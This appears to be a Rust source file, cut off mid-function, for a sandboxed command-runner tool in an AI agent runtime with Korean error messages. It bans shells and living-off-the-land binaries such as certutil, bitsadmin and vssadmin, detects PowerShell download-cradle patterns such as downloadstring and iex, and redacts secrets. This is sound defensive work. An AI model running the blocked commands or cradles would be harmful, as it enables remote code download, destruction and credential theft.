//! Scoped, non-shell, confirmation-gated project command runner tool (`run_project_command`).
//!
//! Runs a single executable directly with tokenized `argv` (never through a shell)
//! strictly inside the canonical project working directory, requiring explicit per-invocation
//! user confirmation (`SuspensionKind::ActionConfirmation`), sanitized environment variables,
//! bounded stdout/stderr capture, output secret redaction, and Windows Job Object
//! process-tree containment.

use super::{ExecutionMode, Tool, ToolContext, ToolOutput};
use crate::agent_rt::clock::CancelToken;
use crate::agent_rt::permission::{has_ntfs_ads, PermissionRequest};
use crate::agent_rt::session::SuspensionKind;
use serde_json::{json, Value};
use std::io::Read;
use std::path::{Component, Path, PathBuf};
use std::process::{Command, Stdio};
use std::sync::atomic::{AtomicBool, AtomicUsize, Ordering};
use std::sync::Arc;
use std::thread;
use std::time::{Duration, Instant};
use unicode_properties::{GeneralCategory, UnicodeGeneralCategory};

pub const RUN_PROJECT_COMMAND: &str = "run_project_command";
pub const DEFAULT_TIMEOUT_SECS: u64 = 30;
pub const MAX_TIMEOUT_SECS: u64 = 120;
pub const DEFAULT_TIMEOUT_MS: u64 = DEFAULT_TIMEOUT_SECS * 1_000;
pub const MAX_TIMEOUT_MS: u64 = MAX_TIMEOUT_SECS * 1_000;
pub const MAX_OUTPUT_BYTES: usize = 64 * 1024;
pub const MAX_ARGS: usize = 64;
pub const MAX_ARG_BYTES: usize = 4_096;
pub const MAX_PROGRAM_BYTES: usize = 512;
pub const MAX_JOB_ACTIVE_PROCESSES: u32 = 32;

const POLL_INTERVAL: Duration = Duration::from_millis(10);
const REPARSE_POINT_ATTR: u32 = 0x0400;

/// Script and non-binary executable extensions blocked from direct execution.
pub const BLOCKED_COMMAND_EXTENSIONS: &[&str] = &[
    "bat", "cmd", "vbs", "vbe", "js", "jse", "wsf", "wsh", "ps1", "psm1", "psd1", "msc", "hta",
    "com", "scr", "pif", "dll", "lnk", "cpl", "reg", "msi", "url", "scf",
];

/// Always-banned executable basenames (matched case-insensitively after stripping
/// directory components, `.exe` suffix, NTFS `:ads`, and trailing dots/spaces).
pub const BANNED_PROGRAMS: &[&str] = &[
    "cmd",
    "command",
    "powershell",
    "pwsh",
    "wscript",
    "cscript",
    "mshta",
    "rundll32",
    "regsvr32",
    "certutil",
    "bitsadmin",
    "msiexec",
    "explorer",
    "forfiles",
    "wsl",
    "bash",
    "sh",
    "zsh",
    "dash",
    "fish",
    "netsh",
    "reg",
    "regedit",
    "runas",
    "net",
    "net1",
    "sc",
    "schtasks",
    "icacls",
    "cacls",
    "takeown",
    "bcdedit",
    "diskpart",
    "vssadmin",
    "wbadmin",
    "wmic",
    "cipher",
    "format",
    "shutdown",
    "reboot",
    "at",
];

const ENV_ALLOWLIST: &[&str] = &[
    "PATH",
    "SYSTEMROOT",
    "WINDIR",
    "TEMP",
    "TMP",
    "NUMBER_OF_PROCESSORS",
    "PROCESSOR_ARCHITECTURE",
    "OS",
    "USERPROFILE",
    "HOMEDRIVE",
    "HOMEPATH",
    "LANG",
    "LC_ALL",
    "TERM",
    "NO_COLOR",
    "CARGO_HOME",
    "RUSTUP_HOME",
];

const ENV_SENSITIVE_SUBSTRINGS: &[&str] = &[
    "KEY",
    "SECRET",
    "TOKEN",
    "PASS",
    "AUTH",
    "CRED",
    "COOKIE",
    "SESSION",
    "OPENAI",
    "ANTHROPIC",
    "CLAUDE",
    "AWS",
    "AZURE",
    "GCP",
    "GITHUB",
    "NARU",
    "COMSPEC",
    "PATHEXT",
];

const TOOL_DESCRIPTION: &str = "Run a single non-shell executable inside the active project \
    directory with tokenized arguments, explicit per-invocation user confirmation, a sanitized \
    environment, bounded output capture, and a hard timeout.";

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ParsedCommandSpec {
    pub program: String,
    pub args: Vec<String>,
    pub working_dir: PathBuf,
    pub timeout: Duration,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct CommandExecutionResult {
    pub exit_code: Option<i32>,
    pub timed_out: bool,
    pub cancelled: bool,
    pub truncated: bool,
    pub stdout: String,
    pub stderr: String,
}

pub struct RunProjectCommand;

fn is_disallowed_text_char(ch: char) -> bool {
    ch == '\0' || ch.is_control() || matches!(ch.general_category(), GeneralCategory::Format)
}

fn contains_shell_metachar(text: &str) -> bool {
    text.chars()
        .any(|ch| matches!(ch, '|' | '&' | ';' | '<' | '>' | '`' | '$' | '\0' | '\r' | '\n'))
}

fn is_unc_path(raw: &str) -> bool {
    raw.starts_with(r"\\") || raw.starts_with("//")
}

fn is_reparse_or_symlink(path: &Path) -> Result<bool, String> {
    let meta = std::fs::symlink_metadata(path)
        .map_err(|_| "경로 메타데이터를 확인하지 못했습니다.".to_owned())?;
    if meta.file_type().is_symlink() {
        return Ok(true);
    }
    #[cfg(windows)]
    {
        use std::os::windows::fs::MetadataExt;
        if (meta.file_attributes() & REPARSE_POINT_ATTR) != 0 {
            return Ok(true);
        }
    }
    Ok(false)
}

/// Normalizes an executable basename for ban/extension checks:
/// takes the final path segment, strips NTFS `:ads`, trims trailing dots/spaces, and folds to ASCII lowercase.
fn normalize_program_leaf(raw: &str) -> String {
    let leaf = raw.rsplit(['\\', '/']).next().unwrap_or(raw);
    let before_ads = leaf.split(':').next().unwrap_or(leaf);
    before_ads.trim_end_matches(['.', ' ']).to_ascii_lowercase()
}

fn is_blocked_program_name(raw: &str) -> Result<(), String> {
    let clean = normalize_program_leaf(raw);
    if clean.is_empty() || clean == "." || clean == ".." {
        return Err("실행 파일 이름이 올바르지 않습니다.".to_owned());
    }
    if let Some((_, ext)) = clean.rsplit_once('.') {
        let ext = ext.trim_end_matches(' ');
        if BLOCKED_COMMAND_EXTENSIONS.contains(&ext) {
            return Err(format!("허용되지 않는 실행 확장자입니다: .{ext}"));
        }
    }
    let stem = clean.strip_suffix(".exe").unwrap_or(&clean);
    let stem = stem.trim_end_matches(['.', ' ']);
    if BANNED_PROGRAMS.contains(&stem) || BANNED_PROGRAMS.contains(&clean.as_str()) {
        return Err(format!("보안 정책상 실행이 금지된 프로그램입니다: {stem}"));
    }
    Ok(())
}

const INTERPRETER_STEMS: &[&str] = &[
    "python", "python3", "py", "node", "deno", "bun", "perl", "ruby", "php", "lua",
];

fn program_stem_lower(program: &str) -> String {
    let clean = normalize_program_leaf(program);
    clean
        .strip_suffix(".exe")
        .unwrap_or(&clean)
        .trim_end_matches(['.', ' '])
        .to_owned()
}

fn has_combined_short_interpreter_flag(raw_arg: &str) -> bool {
    let stripped: String = raw_arg.chars().filter(|&ch| ch != '`').collect();
    let trimmed = stripped.trim();
    if !(trimmed.starts_with('-') || trimmed.starts_with('/')) || trimmed.starts_with("--") {
        return false;
    }
    let body = trimmed.trim_start_matches(['-', '/']);
    let flag_part = body.split(['=', ':']).next().unwrap_or(body);
    !flag_part.is_empty()
        && flag_part.chars().all(|ch| ch.is_ascii_alphabetic())
        && flag_part
            .chars()
            .any(|ch| matches!(ch.to_ascii_lowercase(), 'c' | 'e' | 'p' | 'r'))
}

/// Checks whether tokenized arguments contain obfuscated or suspicious interpreter flags/payloads
/// (stripping PowerShell backticks and leading `-`/`/` option prefixes).
pub fn has_suspicious_interpreter_args(args: &[String]) -> bool {
    let mut i = 0usize;
    while i < args.len() {
        let stripped: String = args[i].chars().filter(|&ch| ch != '`').collect();
        let trimmed = stripped.trim();
        let lower = trimmed.to_ascii_lowercase();

        if contains_dangerous_cradle_pattern(&lower) {
            return true;
        }

        if let Some(after_prefix) = strip_option_prefix(&lower) {
            let (flag_raw, inline_val) = match after_prefix.split_once(['=', ':']) {
                Some((f, v)) => (f, Some(v)),
                None => (after_prefix, None),
            };
            let compact: String = flag_raw
                .chars()
                .filter(|ch| *ch != '-' && *ch != '_')
                .collect();

            if matches!(
                compact.as_str(),
                "enc" | "encodedcommand" | "encoded" | "ec" | "en" | "eval"
            ) {
                return true;
            }

            if matches!(compact.as_str(), "c" | "command" | "cmd" | "e") {
                if let Some(val) = inline_val {
                    if contains_command_payload_danger(val) {
                        return true;
                    }
                }
                if let Some(next_raw) = args.get(i + 1) {
                    let next_lower: String = next_raw
                        .chars()
                        .filter(|&ch| ch != '`')
                        .collect::<String>()
                        .to_ascii_lowercase();
                    if contains_command_payload_danger(&next_lower) {
                        return true;
                    }
                }
            }
        }
        i += 1;
    }
    false
}

/// Program-aware interpreter argument check: enforces global dangerous-payload checks on all
/// binaries (allowing benign flags like `rg -e pattern` or `git commit -e`) while strictly blocking
/// code-evaluation/preload flags (`-e`, `-c`, `-p`, `-r`, `--print`, `--require`, `--import`,
/// combined short flags containing `c`/`e`/`p`/`r`) on script interpreters.
pub fn has_suspicious_args_for_program(program: &str, args: &[String]) -> bool {
    if has_suspicious_interpreter_args(args) {
        return true;
    }
    let stem = program_stem_lower(program);
    let is_interpreter = INTERPRETER_STEMS
        .iter()
        .any(|s| stem == *s || stem.starts_with(&format!("{s}3")));
    if !is_interpreter {
        return false;
    }
    for arg in args {
        if has_combined_short_interpreter_flag(arg) {
            return true;
        }
        let stripped: String = arg.chars().filter(|&ch| ch != '`').collect();
        let lower = stripped.trim().to_ascii_lowercase();
        if let Some(after_prefix) = strip_option_prefix(&lower) {
            let flag_raw = after_prefix.split(['=', ':']).next().unwrap_or(after_prefix);
            let compact: String = flag_raw
                .chars()
                .filter(|ch| *ch != '-' && *ch != '_')
                .collect();
            if matches!(
                compact.as_str(),
                "e" | "eval" | "c" | "command" | "cmd" | "p" | "print" | "r" | "require" | "import"
            ) {
                return true;
            }
        }
    }
    false
}

fn strip_option_prefix(lower: &str) -> Option<&str> {
    if lower.starts_with('-') || lower.starts_with('/') {
        let trimmed = lower.trim_start_matches(['-', '/']);
        if !trimmed.is_empty() {
            return Some(trimmed);
        }
    }
    None
}

fn contains_dangerous_cradle_pattern(lower: &str) -> bool {
    const PATTERNS: &[&str] = &[
        "invoke-expression",
        "downloadstring",
        "downloadfile",
        "frombase64string",
        "new-object net.webclient",
        "net.webclient",
        "invoke-webrequest",
        "start-process",
    ];
    PATTERNS.iter().any(|pat| lower.contains(pat))
}

fn contains_command_payload_danger(lower: &str) -> bool {
    if contains_dangerous_cradle_pattern(lower) {
        return true;
    }
    if lower.contains("&&")
        || lower.contains("||")
        || lower.contains(';')
        || lower.contains('|')
        || lower.contains("$(")
        || lower.contains("child_process")
    {
        return true;
    }
    // Match standalone `iex` token (e.g., `iex (...)` or `iex $x`).
    lower
        .split(|ch: char| !ch.is_ascii_alphanumeric() && ch != '_' && ch != '-')
        .any(|tok| tok == "iex")
}

/// Resolves and canonicalizes a working directory strictly inside `project_cwd`,
/// rejecting parent traversal, absolute/prefix paths, NTFS ADS, symlinks, and reparse points.
pub fn resolve_scoped_cwd(project_cwd: &Path, subdir: Option<&str>) -> Result<PathBuf, String> {
    if is_reparse_or_symlink(project_cwd)? {
        return Err("프로젝트 작업 폴더가 심볼릭 링크 또는 리파스 포인트입니다.".to_owned());
    }
    let root = std::fs::canonicalize(project_cwd)
        .map_err(|_| "프로젝트 작업 폴더를 확인할 수 없습니다.".to_owned())?;
    if !root.is_dir() {
        return Err("프로젝트 작업 폴더가 디렉터리가 아닙니다.".to_owned());
    }

    let Some(raw_subdir) = subdir.map(str::trim).filter(|s| !s.is_empty()) else {
        return Ok(root);
    };
    if raw_subdir.chars().any(is_disallowed_text_char)
        || is_unc_path(raw_subdir)
        || raw_subdir.contains(':')
    {
        return Err("하위 작업 폴더 경로에 허용되지 않는 문자가 포함되어 있습니다.".to_owned());
    }

    let rel = Path::new(raw_subdir);
    if has_ntfs_ads(rel) {
        return Err("하위 작업 폴더 경로에 NTFS ADS 표기가 허용되지 않습니다.".to_owned());
    }

    let mut current = root.clone();
    for comp in rel.components() {
        match comp {
            Component::CurDir => {}
            Component::Normal(seg) => {
                current.push(seg);
                if is_reparse_or_symlink(&current)? {
                    return Err("하위 작업 폴더 경로에 심볼릭 링크 또는 리파스 포인트가 포함되어 있습니다.".to_owned());
                }
            }
            Component::ParentDir | Component::RootDir | Component::Prefix(_) => {
                return Err("하위 작업 폴더는 프로젝트 폴더 내부의 상대 경로여야 합니다.".to_owned());
            }
        }
    }

    let resolved = std::fs::canonicalize(&current)
        .map_err(|_| "하위 작업 폴더를 확인할 수 없습니다.".to_owned())?;
    if !resolved.starts_with(&root) || !resolved.is_dir() {
        return Err("하위 작업 폴더가 프로젝트 경계를 벗어났습니다.".to_owned());
    }
    Ok(resolved)
}

fn resolve_bare_program_on_path(bare: &str) -> Result<String, String> {
    let env = sanitized_command_env();
    let path_val = env
        .iter()
        .find(|(k, _)| k.eq_ignore_ascii_case("PATH"))
        .map(|(_, v)| v.as_str())
        .unwrap_or("");
    let has_ext = Path::new(bare).extension().is_some();

    for dir in std::env::split_paths(path_val) {
        if dir.as_os_str().is_empty() || dir.is_relative() {
            continue;
        }
        if is_reparse_or_symlink(&dir).unwrap_or(true) {
            continue;
        }
        let mut candidates = Vec::with_capacity(2);
        #[cfg(windows)]
        {
            if !has_ext {
                candidates.push(dir.join(format!("{bare}.exe")));
            }
            candidates.push(dir.join(bare));
        }
        #[cfg(not(windows))]
        {
            let _ = has_ext;
            candidates.push(dir.join(bare));
        }
        for candidate in candidates {
            if !candidate.exists() {
                continue;
            }
            if is_reparse_or_symlink(&candidate)? {
                return Err("PATH 실행 파일이 심볼릭 링크 또는 리파스 포인트여서 차단되었습니다.".to_owned());
            }
            let resolved = std::fs::canonicalize(&candidate)
                .map_err(|_| "실행 파일의 정규 경로를 확인하지 못했습니다.".to_owned())?;
            if !resolved.is_file() {
                continue;
            }
            #[cfg(windows)]
            {
                let is_exe = resolved
                    .extension()
                    .and_then(|e| e.to_str())
                    .is_some_and(|e| e.eq_ignore_ascii_case("exe"));
                if !is_exe {
                    return Err("허용되지 않는 실행 확장자입니다 (.exe만 허용).".to_owned());
                }
            }
            let resolved_str = resolved.to_string_lossy().into_owned();
            is_blocked_program_name(&resolved_str)?;
            return Ok(resolved_str);
        }
    }
    Err(format!("실행 파일을 PATH에서 찾을 수 없습니다: {bare}"))
}

fn validate_program(raw_program: &str, canonical_cwd: &Path) -> Result<String, String> {
    let trimmed = raw_program.trim();
    if trimmed.is_empty() || trimmed.len() > MAX_PROGRAM_BYTES {
        return Err("program은 1~512바이트 문자열이어야 합니다.".to_owned());
    }
    if trimmed.chars().any(is_disallowed_text_char) || contains_shell_metachar(trimmed) {
        return Err("program에 제어 문자, BiDi 문자 또는 셸 메타문자가 포함되어 있습니다.".to_owned());
    }
    if is_unc_path(trimmed) {
        return Err("UNC 경로 실행은 허용되지 않습니다.".to_owned());
    }
    if trimmed.contains('~') {
        return Err("8.3 짧은 파일 이름(~) 형식은 보안상 허용되지 않습니다.".to_owned());
    }
    let path = Path::new(trimmed);
    if has_ntfs_ads(path) || trimmed.contains(':') {
        return Err("program에 드라이브 문자 또는 NTFS ADS 표기가 허용되지 않습니다.".to_owned());
    }
    is_blocked_program_name(trimmed)?;

    let has_sep = trimmed.contains('\\') || trimmed.contains('/');
    if !has_sep {
        if trimmed == "." || trimmed == ".." {
            return Err("program 이름이 올바르지 않습니다.".to_owned());
        }
        return resolve_bare_program_on_path(trimmed);
    }

    // Relative path to a project-local executable: walk and validate strictly inside `canonical_cwd`.
    let mut current = canonical_cwd.to_path_buf();
    for comp in path.components() {
        match comp {
            Component::CurDir => {}
            Component::Normal(seg) => {
                current.push(seg);
                if is_reparse_or_symlink(&current)? {
                    return Err("program 경로에 심볼릭 링크 또는 리파스 포인트가 포함되어 있습니다.".to_owned());
                }
            }
            Component::ParentDir | Component::RootDir | Component::Prefix(_) => {
                return Err("program은 단일 실행 파일 이름 또는 프로젝트 내부 상대 경로여야 합니다.".to_owned());
            }
        }
    }
    let resolved = std::fs::canonicalize(&current)
        .map_err(|_| "프로젝트 내부 실행 파일을 찾을 수 없습니다.".to_owned())?;
    if !resolved.starts_with(canonical_cwd) || !resolved.is_file() {
        return Err("program이 프로젝트 경계를 벗어났거나 일반 파일이 아닙니다.".to_owned());
    }
    #[cfg(windows)]
    {
        let is_exe = resolved
            .extension()
            .and_then(|e| e.to_str())
            .is_some_and(|e| e.eq_ignore_ascii_case("exe"));
        if !is_exe {
            return Err("프로젝트 내부 실행 파일은 .exe 확장자만 허용됩니다.".to_owned());
        }
    }
    let resolved_str = resolved.to_string_lossy().into_owned();
    is_blocked_program_name(&resolved_str)?;
    Ok(resolved_str)
}

fn parse_timeout(arguments: &Value) -> Result<Duration, String> {
    if let Some(ms_val) = arguments.get("timeout_ms") {
        let Some(ms) = ms_val.as_u64() else {
            return Err("timeout_ms는 양의 정수여야 합니다.".to_owned());
        };
        if ms == 0 || ms > MAX_TIMEOUT_MS {
            return Err(format!("timeout_ms는 1~{MAX_TIMEOUT_MS} 범위여야 합니다."));
        }
        return Ok(Duration::from_millis(ms));
    }
    if let Some(secs_val) = arguments.get("timeout_secs") {
        let Some(secs) = secs_val.as_u64() else {
            return Err("timeout_secs는 양의 정수여야 합니다.".to_owned());
        };
        if secs == 0 || secs > MAX_TIMEOUT_SECS {
            return Err(format!("timeout_secs는 1~{MAX_TIMEOUT_SECS} 범위여야 합니다."));
        }
        return Ok(Duration::from_secs(secs));
    }
    Ok(Duration::from_millis(DEFAULT_TIMEOUT_MS))
}

/// Validates JSON tool arguments and resolves the canonical scoped working directory.
pub fn parse_command_spec(arguments: &Value, project_cwd: &Path) -> Result<ParsedCommandSpec, String> {
    let Some(obj) = arguments.as_object() else {
        return Err("명령 인수는 JSON 객체여야 합니다.".to_owned());
    };
    for key in obj.keys() {
        if !matches!(key.as_str(), "program" | "args" | "subdir" | "timeout_ms" | "timeout_secs") {
            return Err(format!("알 수 없는 인수입니다: {key}"));
        }
    }
    let Some(raw_program) = obj.get("program").and_then(Value::as_str) else {
        return Err("program 문자열이 필요합니다.".to_owned());
    };
    let subdir = match obj.get("subdir") {
        None | Some(Value::Null) => None,
        Some(Value::String(s)) => Some(s.as_str()),
        Some(_) => return Err("subdir는 문자열이어야 합니다.".to_owned()),
    };

    let working_dir = resolve_scoped_cwd(project_cwd, subdir)?;
    let program = validate_program(raw_program, &working_dir)?;

    let mut args = Vec::new();
    if let Some(raw_args) = obj.get("args") {
        let Some(arr) = raw_args.as_array() else {
            return Err("args는 문자열 배열이어야 합니다.".to_owned());
        };
        if arr.len() > MAX_ARGS {
            return Err(format!("args는 최대 {MAX_ARGS}개까지 허용됩니다."));
        }
        for item in arr {
            let Some(s) = item.as_str() else {
                return Err("args의 모든 항목은 문자열이어야 합니다.".to_owned());
            };
            if s.len() > MAX_ARG_BYTES {
                return Err(format!("개별 인수는 최대 {MAX_ARG_BYTES}바이트까지 허용됩니다."));
            }
            if s.chars().any(is_disallowed_text_char) {
                return Err("args에 NUL, 제어 문자 또는 BiDi 문자가 포함되어 있습니다.".to_owned());
            }
            args.push(s.to_owned());
        }
    }

    if has_suspicious_args_for_program(&program, &args) {
        return Err("보안 정책상 위험한 인터프리터 옵션 또는 명령 조합이 감지되었습니다.".to_owned());
    }

    let timeout = parse_timeout(arguments)?;
    Ok(ParsedCommandSpec {
        program,
        args,
        working_dir,
        timeout,
    })
}

/// Filters candidate environment pairs down to the explicit allowlist, strips `COMSPEC`
/// and sensitive credential keys, and injects hardcoded `PATHEXT=.EXE`.
pub fn sanitize_env_pairs<'a>(
    pairs: impl IntoIterator<Item = (&'a str, &'a str)>,
) -> Vec<(String, String)> {
    let mut out = Vec::new();
    for (key, value) in pairs {
        let upper = key.to_ascii_uppercase();
        if !ENV_ALLOWLIST.contains(&upper.as_str()) {
            continue;
        }
        if ENV_SENSITIVE_SUBSTRINGS
            .iter()
            .any(|needle| upper.contains(needle))
        {
            continue;
        }
        if value.contains('\0') {
            continue;
        }
        out.push((key.to_owned(), value.to_owned()));
    }
    out.push(("PATHEXT".to_owned(), ".EXE".to_owned()));
    out
}

/// Builds a sanitized child environment from the current process environment.
pub fn sanitized_command_env() -> Vec<(String, String)> {
    let current: Vec<(String, String)> = std::env::vars().collect();
    sanitize_env_pairs(current.iter().map(|(k, v)| (k.as_str(), v.as_str())))
}

/// Strips BiDi/control characters (preserving `\n` and `\t`) and redacts common secret/PAN patterns.
pub fn scrub_command_output(raw: &str) -> String {
    let cleaned: String = raw
        .chars()
        .filter(|&ch| {
            if ch == '\n' || ch == '\t' {
                return true;
            }
            if ch == '\r' {
                return false;
            }
            !ch.is_control() && !matches!(ch.general_category(), GeneralCategory::Format)
        })
        .collect();

    let after_pem = redact_pem_private_keys(&cleaned);
    let after_bearer = redact_bearer_tokens(&after_pem);
    let after_prefixed = redact_prefixed_tokens(&after_bearer);
    redact_luhn_digit_sequences(&after_prefixed)
}

fn redact_pem_private_keys(input: &str) -> String {
    let mut out = String::with_capacity(input.len());
    let mut rest = input;
    while let Some(begin_idx) = rest.find("-----BEGIN ") {
        out.push_str(&rest[..begin_idx]);
        let after_begin = &rest[begin_idx..];
        let Some(header_end) = after_begin.find("-----") else {
            out.push_str(after_begin);
            return out;
        };
        let after_first_dashes = &after_begin[header_end + 5..];
        let Some(second_dashes) = after_first_dashes.find("-----") else {
            out.push_str(after_begin);
            return out;
        };
        let header_label = &after_first_dashes[..second_dashes];
        let kind_label = header_label.strip_prefix("BEGIN ").unwrap_or(header_label);
        if kind_label.contains("PRIVATE KEY") {
            let end_marker = format!("-----END {kind_label}-----");
            if let Some(end_idx) = after_begin.find(&end_marker) {
                out.push_str("[REDACTED]");
                rest = &after_begin[end_idx + end_marker.len()..];
                continue;
            }
            // Output truncated mid-key (or missing END banner): fail closed and redact remainder.
            out.push_str("[REDACTED]");
            return out;
        }
        let advance = header_end + 5 + second_dashes + 5;
        out.push_str(&after_begin[..advance]);
        rest = &after_begin[advance..];
    }
    out.push_str(rest);
    out
}

fn redact_bearer_tokens(input: &str) -> String {
    let bytes = input.as_bytes();
    let mut out = String::with_capacity(input.len());
    let mut i = 0usize;
    while i < bytes.len() {
        let remaining = &input[i..];
        if remaining.len() >= 7
            && remaining
                .get(..7)
                .is_some_and(|head| head.eq_ignore_ascii_case("bearer "))
        {
            let token_start = i + 7;
            let mut token_end = token_start;
            while token_end < bytes.len() {
                let b = bytes[token_end];
                if b.is_ascii_alphanumeric() || matches!(b, b'.' | b'-' | b'_' | b'~' | b'+' | b'/' | b'=') {
                    token_end += 1;
                } else {
                    break;
                }
            }
            if token_end > token_start {
                out.push_str("Bearer [REDACTED]");
                i = token_end;
                continue;
            }
        }
        if let Some(ch) = remaining.chars().next() {
            out.push(ch);
            i += ch.len_utf8();
        } else {
            break;
        }
    }
    out
}

fn is_token_char(b: u8, allow_underscore: bool, allow_hyphen: bool) -> bool {
    b.is_ascii_alphanumeric()
        || (allow_underscore && b == b'_')
        || (allow_hyphen && b == b'-')
}

fn redact_prefixed_tokens(input: &str) -> String {
    let bytes = input.as_bytes();
    let mut out = String::with_capacity(input.len());
    let mut i = 0usize;
    while i < bytes.len() {
        let prev_is_ident = i > 0
            && (bytes[i - 1].is_ascii_alphanumeric() || bytes[i - 1] == b'_');
        let remaining = &input[i..];
        if !prev_is_ident {
            if remaining.starts_with("sk-") {
                let mut end = i + 3;
                while end < bytes.len() && is_token_char(bytes[end], true, true) {
                    end += 1;
                }
                if end - (i + 3) >= 16 {
                    out.push_str("[REDACTED]");
                    i = end;
                    continue;
                }
            } else if remaining.starts_with("ghp_") {
                let mut end = i + 4;
                while end < bytes.len() && bytes[end].is_ascii_alphanumeric() {
                    end += 1;
                }
                if end - (i + 4) >= 20 {
                    out.push_str("[REDACTED]");
                    i = end;
                    continue;
                }
            } else if remaining.len() >= 5
                && remaining.starts_with("xox")
                && matches!(bytes[i + 3], b'b' | b'a' | b'p' | b'r' | b's')
                && bytes[i + 4] == b'-'
            {
                let mut end = i + 5;
                while end < bytes.len() && is_token_char(bytes[end], false, true) {
                    end += 1;
                }
                if end - (i + 5) >= 10 {
                    out.push_str("[REDACTED]");
                    i = end;
                    continue;
                }
            }
        }
        if let Some(ch) = remaining.chars().next() {
            out.push(ch);
            i += ch.len_utf8();
        } else {
            break;
        }
    }
    out
}

fn is_valid_luhn(digits: &[u8]) -> bool {
    if !(13..=19).contains(&digits.len()) {
        return false;
    }
    let mut sum = 0u32;
    let mut double = false;
    for &d in digits.iter().rev() {
        let mut v = u32::from(d - b'0');
        if double {
            v *= 2;
            if v > 9 {
                v -= 9;
            }
        }
        sum += v;
        double = !double;
    }
    sum.is_multiple_of(10)
}

fn redact_luhn_digit_sequences(input: &str) -> String {
    let bytes = input.as_bytes();
    let mut out = String::with_capacity(input.len());
    let mut i = 0usize;
    while i < bytes.len() {
        if bytes[i].is_ascii_digit() {
            let mut j = i;
            let mut digits = Vec::new();
            let mut last_digit_end = i;
            let mut sep_run = 0usize;
            while j < bytes.len() {
                if bytes[j].is_ascii_digit() {
                    digits.push(bytes[j]);
                    j += 1;
                    last_digit_end = j;
                    sep_run = 0;
                } else if (bytes[j] == b' ' || bytes[j] == b'-') && sep_run == 0 {
                    sep_run = 1;
                    j += 1;
                } else {
                    break;
                }
            }
            if is_valid_luhn(&digits) {
                out.push_str("[REDACTED]");
                i = last_digit_end;
                continue;
            }
            out.push_str(&input[i..last_digit_end]);
            i = last_digit_end;
            continue;
        }
        if let Some(ch) = input[i..].chars().next() {
            out.push(ch);
            i += ch.len_utf8();
        } else {
            break;
        }
    }
    out
}

#[cfg(windows)]
#[link(name = "ntdll")]
unsafe extern "system" {
    fn NtResumeProcess(process: *mut core::ffi::c_void) -> i32;
}

/// RAII Windows Job Object keeping the child and all descendants inside a bounded
/// process tree. Must stay on the local stack inside `run_command_spec` (never sent across threads).
#[cfg(windows)]
struct ProcessTreeJob(windows::Win32::Foundation::HANDLE);

#[cfg(windows)]
impl ProcessTreeJob {
    fn create() -> Result<Self, String> {
        use std::mem::size_of;
        use windows::core::PCWSTR;
        use windows::Win32::System::JobObjects::{
            CreateJobObjectW, JobObjectExtendedLimitInformation, SetInformationJobObject,
            JOBOBJECT_EXTENDED_LIMIT_INFORMATION, JOB_OBJECT_LIMIT_ACTIVE_PROCESS,
            JOB_OBJECT_LIMIT_KILL_ON_JOB_CLOSE,
        };

        let handle = unsafe { CreateJobObjectW(None, PCWSTR::null()) }
            .map_err(|_| "작업 객체를 생성하지 못했습니다.".to_owned())?;
        let job = Self(handle);
        let mut info = JOBOBJECT_EXTENDED_LIMIT_INFORMATION::default();
        info.BasicLimitInformation.LimitFlags =
            JOB_OBJECT_LIMIT_KILL_ON_JOB_CLOSE | JOB_OBJECT_LIMIT_ACTIVE_PROCESS;
        info.BasicLimitInformation.ActiveProcessLimit = MAX_JOB_ACTIVE_PROCESSES;
        unsafe {
            SetInformationJobObject(
                job.0,
                JobObjectExtendedLimitInformation,
                (&info as *const JOBOBJECT_EXTENDED_LIMIT_INFORMATION).cast(),
                size_of::<JOBOBJECT_EXTENDED_LIMIT_INFORMATION>() as u32,
            )
        }
        .map_err(|_| "작업 객체 제한을 설정하지 못했습니다.".to_owned())?;
        Ok(job)
    }

    fn assign_child(&self, child: &std::process::Child) -> Result<(), String> {
        use std::os::windows::io::AsRawHandle;
        use windows::Win32::Foundation::HANDLE;
        use windows::Win32::System::JobObjects::AssignProcessToJobObject;

        let proc_handle = HANDLE(child.as_raw_handle());
        unsafe { AssignProcessToJobObject(self.0, proc_handle) }
            .map_err(|_| "자식 프로세스를 작업 객체에 연결하지 못했습니다.".to_owned())
    }

    fn resume_child(&self, child: &std::process::Child) -> Result<(), String> {
        use std::os::windows::io::AsRawHandle;
        let status = unsafe { NtResumeProcess(child.as_raw_handle()) };
        if status < 0 {
            self.terminate_tree();
            return Err("자식 프로세스 실행을 재개하지 못했습니다.".to_owned());
        }
        Ok(())
    }

    fn terminate_tree(&self) {
        use windows::Win32::System::JobObjects::TerminateJobObject;
        let _ = unsafe { TerminateJobObject(self.0, 1) };
    }
}

#[cfg(windows)]
impl Drop for ProcessTreeJob {
    fn drop(&mut self) {
        self.terminate_tree();
        let _ = unsafe { windows::Win32::Foundation::CloseHandle(self.0) };
    }
}

fn spawn_bounded_reader<R: Read + Send + 'static>(
    mut reader: R,
    shared_used: Arc<AtomicUsize>,
    truncated: Arc<AtomicBool>,
) -> thread::JoinHandle<Vec<u8>> {
    thread::spawn(move || {
        let mut out = Vec::new();
        let mut buf = [0u8; 4_096];
        loop {
            match reader.read(&mut buf) {
                Ok(0) => break,
                Ok(n) => {
                    let prev = shared_used.fetch_add(n, Ordering::AcqRel);
                    if prev < MAX_OUTPUT_BYTES {
                        let keep = (MAX_OUTPUT_BYTES - prev).min(n);
                        out.extend_from_slice(&buf[..keep]);
                        if keep < n {
                            truncated.store(true, Ordering::Release);
                        }
                    } else {
                        truncated.store(true, Ordering::Release);
                    }
                }
                Err(err) if err.kind() == std::io::ErrorKind::Interrupted => continue,
                Err(_) => break,
            }
        }
        out
    })
}

/// Spawns and waits for a validated [`ParsedCommandSpec`] inside a contained process tree.
pub fn execute_command_spec(
    spec: &ParsedCommandSpec,
    cancel: &CancelToken,
) -> Result<CommandExecutionResult, String> {
    if cancel.is_cancelled() {
        return Ok(CommandExecutionResult {
            exit_code: None,
            timed_out: false,
            cancelled: true,
            truncated: false,
            stdout: String::new(),
            stderr: String::new(),
        });
    }

    if is_reparse_or_symlink(&spec.working_dir)? || !spec.working_dir.is_dir() {
        return Err("작업 폴더가 유효하지 않거나 심볼릭 링크/리파스 포인트입니다.".to_owned());
    }
    let prog_path = Path::new(&spec.program);
    if is_reparse_or_symlink(prog_path)? || !prog_path.is_file() {
        return Err("실행 파일이 유효하지 않거나 심볼릭 링크/리파스 포인트입니다.".to_owned());
    }
    #[cfg(windows)]
    {
        let is_exe = prog_path
            .extension()
            .and_then(|e| e.to_str())
            .is_some_and(|e| e.eq_ignore_ascii_case("exe"));
        if !is_exe {
